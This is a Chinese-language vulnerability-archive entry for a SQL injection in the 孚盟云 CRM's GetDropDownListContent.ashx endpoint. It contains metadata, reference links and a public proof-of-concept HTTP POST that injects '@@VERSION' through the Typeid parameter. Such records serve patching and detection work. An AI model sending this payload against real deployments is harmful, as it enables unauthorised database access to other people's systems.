---
title: 孚盟云 GetDropDownListContent.ashx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 孚盟云
product: 孚盟云
published: '2025-10-17'
poc: Public
language: http
source: https://vip.vulbox.com/detail/1979062219748544512
biupoc_url: https://poc.biu.life/ti/g2nE-oROdGcB75Os-qoL-Ax5NpMdM5xFBlrnDszN6oNJEVzfohcjPNM5lxoiyH4wERPGP7mqZzZZBOD3HYsg-Sh_i5kwP5jAwZ79FQhVeJ8
references:
- https://mrxn.net/jswz/fumacrm-GetDropDownListContent-sqli.html
- https://cn-sec.com/archives/4621502.html
- https://www.ddpoc.com/DVB-2025-10290.html
- https://cn-sec.com/archives/4606787.html
- https://blog.csdn.net/nnn2188185/article/details/153844207
- https://cn-sec.com/archives/tag/getdropdownlistcontent-ashx
---

# 孚盟云 GetDropDownListContent.ashx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/g2nE-oROdGcB75Os-qoL-Ax5NpMdM5xFBlrnDszN6oNJEVzfohcjPNM5lxoiyH4wERPGP7mqZzZZBOD3HYsg-Sh_i5kwP5jAwZ79FQhVeJ8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：孚盟云
- **收录日期**：2025-10-17
- **PoC 状态**：Public

## 描述

孚盟云 GetDropDownListContent.ashx SQL注入漏洞

## PoC

```http
POST /Ajax/GetDropDownListContent.ashx HTTP/1.1
Content-Type: application/x-www-form-urlencoded

action=getType&Typeid=-1/@@VERSION
```

独立文件：[`pocs/2025/2025_孚盟云-getdropdownlistcontent-ashx-sql注入漏洞.http`](../../pocs/2025/2025_孚盟云-getdropdownlistcontent-ashx-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/1979062219748544512
- https://mrxn.net/jswz/fumacrm-GetDropDownListContent-sqli.html
- https://cn-sec.com/archives/4621502.html
- https://www.ddpoc.com/DVB-2025-10290.html
- https://cn-sec.com/archives/4606787.html
- https://blog.csdn.net/nnn2188185/article/details/153844207
- https://cn-sec.com/archives/tag/getdropdownlistcontent-ashx
